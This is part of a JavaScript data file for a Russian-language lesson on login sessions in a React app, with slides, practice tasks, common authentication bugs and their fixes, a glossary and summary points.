      { type: 'type', project: 'Отель, который помнит', tag: 'проект урока', section: 'Практика', title: 'Проект <em>«Отель, который помнит»</em>', lead: 'Гость берёт карту один раз, и лифт везёт его на любой этаж.', minutes: 14, self: 'Нажмите «Собрать проект»: код печатают поверх бледного образца, и после каждого шага страница справа уже работает. Кнопка «Обновить» делает то же, что F5. Внизу видно, что лежит в localStorage и какие запросы ушли.\n\nНа стойке называют только имя, пароля здесь нет: вход с паролем вы сделаете в практике. Отвечает учебный сервер прямо в браузере.', notes: 'Каждый печатает в своём темпе. На слайде видно, сколько собрал каждый. Ждать всех не нужно: не успели, продолжат дома с того же места.\n\nПосле шага 1 спросите: «запись в памяти есть, почему карты нет?» Её ещё никто не читает, это шаг 2. После шага 4 обратите внимание на адрес: «куда гость ехал» лежит после ?to=. На слайде урока то же самое хранит state.from, это два способа сделать одно.\n\nПосле шага 6 спросите, что будет, если в ask вместо false оставить true и сервер всегда отвечает 401: запросы пойдут по кругу.\n\nКто закончил, пусть откроет у себя скачанный проект и сверит «Память браузера» с вкладкой Application в F12.' },
      { self: 'В классе эту практику каждый делает сам, шаг за шагом, а преподаватель помогает. Сделайте так же.\n\nСкачайте ZIP и распакуйте. Два терминала: в папке api npm install, npm run db:reset и npm start, в папке web npm install и npm run dev. Форма входа, адреса и useAuth уже готовы, вы пишете саму сессию. Смотрите DevTools: Application → Local Storage и Network.',
        type: 'practice', practice: 'joint', tag: 'каждый сам', section: 'Практика', title: 'Практика: <em>вход на странице</em>',
        lead: 'Токен в каждом запросе, AuthProvider, страница входа, RequireAuth, шапка и выход, плохой токен.', minutes: 21,
        notes: 'Каждый делает сам по шагам ТЗ, вы ходите по классу и помогаете; где многие застряли, покажите шаг на экране. Сценарий: teacher/JOINT-GUIDE.md.' },
      { self: 'Проверьте себя: это те же пункты, что были на обложке. Получится сделать каждый без подсказки? Если не уверены, нажмите «К слайду» и вернитесь к теме.\n\nДальше самостоятельная работа. Домашнее задание ждёт в кабинете.',
        type: 'end', section: 'Итог', minutes: 3, notes: 'Откройте пункты по одному: группа говорит своими словами, вы открываете главное.' },
      { self: 'Весь урок на одном экране. Если какая-то строка непонятна, вернитесь к слайду с этой темой (кнопка «Слайды» внизу справа или клавиша G).',
        type: 'summary', part: 'concepts', tag: 'шпаргалка', section: 'Итог', title: 'Весь урок <em>на одном экране</em>',
        lead: 'Сфотографируйте или скачайте: она есть в архиве.', minutes: 1, notes: 'Не читайте: покажите и скажите, что она есть в архиве (SUMMARY.md).' },
      { self: 'Дополнительное задание: регистрация в дневнике. Адреса /login и /register, регистрация и сразу вход, подсказка тому, чей email уже занят.\n\nПосле каждого шага смотрите Local Storage и Network.',
        type: 'practice', practice: 'solo', tag: 'по желанию', section: 'Практика', title: 'Дополнительно: <em>регистрация в дневнике</em>',
        lead: 'Адреса /login и /register, регистрация и сразу вход, занятый email.', minutes: 10,
        notes: 'Для тех, кто сделал практику урока раньше. Подглядывать в практику урока можно. Не успели: по желанию дома.' },
    ],

    bugs: [
      { title: 'Токен в useState', problem: 'Вошли в приложение, нажали F5, и снова просит войти.', ask: 'Где хранится токен?', bad: 'const [token, setToken] = useState(null);\n// F5 → снова вход', good: 'const [token, setToken] = useState(getToken);\n// getToken читает localStorage', why: 'Состояние React живёт до перезагрузки. localStorage живёт дольше.' },
      { title: 'Забыли Bearer', problem: 'Токен отправляем, а сервер отвечает 401 «Нужен токен».', ask: 'В каком виде ждут заголовок Authorization?', bad: 'headers: { Authorization: token }', good: 'headers: { Authorization: "Bearer " + token }', why: 'JwtGuard ждёт «Bearer <токен>», иначе 401 «Нужен токен».' },
      { title: 'Вечный повтор', problem: 'Токен истёк, и запросы обновления пошли без конца.', ask: 'Сколько раз можно повторять запрос?', bad: 'if (res.status === 401) {\n  await refresh();\n  return request(method, path); // и снова 401…\n}', good: 'if (retry && (await refreshOnce()))\n  return request(method, path, body, false);', why: 'Повтор ровно один. Иначе бесконечный круг запросов.' },
      { title: 'Кэш прошлого', problem: 'Вышли из аккаунта, вошёл другой пользователь и видит чужие заметки.', ask: 'Что нужно очистить при выходе?', bad: 'logout() { setToken(null); }\n// Бекзат видит заметки Айпери', good: 'logout() { setToken(null);\n  queryClient.removeQueries(); }', why: 'React Query помнит ответы. При смене пользователя кэш чистим.' },
      { title: 'Вход по кругу', problem: 'Ввели неверный пароль и получили «Сессия истекла».', ask: 'Как отличить неверный пароль от истёкшей сессии?', bad: '// 401 на /auth/login → «Сессия истекла»\nif (res.status === 401) logout();', good: 'if (res.status === 401 && access) …\n// без токена 401 значит неверный пароль', why: 'Неверный пароль это не истёкшая сессия. Смотрим, был ли токен.' },
      { title: 'Защита только на клиенте', problem: 'Кнопка «Удалить» видна только админу, а удалить может любой через консоль.', ask: 'Где на самом деле защищают права?', bad: '// кнопка «Удалить» видна только admin\n// а на сервере @Roles нет', good: '@Roles("admin") @Delete(":id") …\n// + RequireRole для удобства', why: 'Клиент можно обойти консолью. Защищает только сервер.' },
    ],

    practice: {
      joint: {
        title: 'Вход на странице', files: 'TASK.ts',
        tasks: [
          ['Токен', 'localStorage', 'Bearer'],
          ['Контекст', 'AuthProvider', 'НОВОЕ'],
          ['Вход', 'LoginPage', '401 / 200'],
          ['Охрана', 'RequireAuth', 'Navigate'],
          ['Кто я', 'useMe', 'staleTime'],
          ['F5', 'useState(getToken)', 'остались'],
          ['Плохой токен', 'auth:expired', 'Вход'],
          ['Итог', 'консоль', '9 строк'],
        ],
      },
      solo: {
        title: 'Регистрация в дневнике', files: 'TASK.ts',
        tasks: [
          ['Адреса', 'Routes', '/register'],
          ['Ссылки', 'Link', 'вход ↔ рег.'],
          ['Регистрация', 'register + login', '201 → 200'],
          ['Ошибки', 'с сервера', '400, 409'],
          ['Занятый email', 'state', 'Войти'],
          ['Итог', 'консоль', '6 строк'],
        ],
      },
    },

    glossary: [
      ['Сессия', 'session', '«сешн»', 'вошёл и остался'],
      ['Хранилище браузера', 'localStorage', '«локал сторидж»', 'переживает F5'],
      ['Контекст', 'context', '«контекст»', 'AuthProvider'],
      ['Защищённый маршрут', 'protected route', '«протектед раут»', 'RequireAuth'],
      ['Перенаправление', 'redirect', '«редирект»', '<Navigate to="/login" />'],
      ['Адрес возврата', 'return URL', '«ретёрн ю-ар-эл»', 'state.from'],
      ['Тихое обновление', 'silent refresh', '«сайлент рефреш»', '401 → refresh → повтор'],
      ['Повтор запроса', 'retry', '«ретрай»', 'ровно один'],
      ['Гонка', 'race condition', '«рейс кондишн»', 'два refresh сразу'],
      ['Межсайтовый скрипт', 'XSS', '«икс-эс-эс»', 'чужой JS читает localStorage'],
      ['Куки только для HTTP', 'httpOnly cookie', '«эйч-ти-ти-пи онли»', 'JS не видит'],
      ['Выход', 'logout', '«логаут»', 'POST /auth/logout'],
      ['Вложенный маршрут', 'nested route', '«нестед раут»', '<Outlet />'],
      ['Не доверяй клиенту', 'never trust the client', '«невер траст»', 'защита на сервере'],
    ],

    summary: [
      ['Токен', 'storage', ['`localStorage` переживает F5.', 'В запросе заголовок `Authorization: Bearer …`.', 'Цена: токен прочитает любой скрипт страницы.']],
      ['Контекст', 'AuthProvider', ['`useState(getToken)` читает токен при старте.', '`login`, `logout` и `useAuth()` для всех страниц.', 'Выход чистит кэш: `removeQueries()`.']],
      ['Охрана', 'RequireAuth', ['Нет токена: `<Navigate to="/login" />`.', '`state.from`: вернуть после входа.', 'Токен есть: сначала `/me`, жив ли он.']],
      ['Обновление', 'silent refresh', ['401 с токеном: refresh и один повтор.', 'Общий Promise: три 401, один refresh.', 'Не вышло: «Сессия истекла». 401 без токена: неверный пароль.']],
      ['Роль', 'client role', ['`RequireRole` это удобство, не защита.', 'Данные защищает `@Roles` на сервере.', 'Выход сначала на сервере: `POST /auth/logout`.']],
    ],
    exceptions: [
      'Токен в useState пропадает после F5: храним в localStorage.',
      'Заголовок: "Bearer " + токен, с пробелом.',
      '401 при входе (неверный пароль) не значит «сессия истекла».',
      'При выходе чистим кэш React Query, иначе видны данные прошлого пользователя.',
      'useMe без staleTime делает лишний запрос /me на каждой странице.',
      'Повтор после refresh ровно один, иначе бесконечный круг.',
      'Два 401 одновременно: один refresh (общий Promise).',
      'Navigate с replace: «Назад» не вернёт на закрытую страницу.',
      'RequireRole скрывает страницу, но данные защищает только сервер.',
      'localStorage читает любой JS страницы: берегитесь XSS.',
    ],
  };
})();
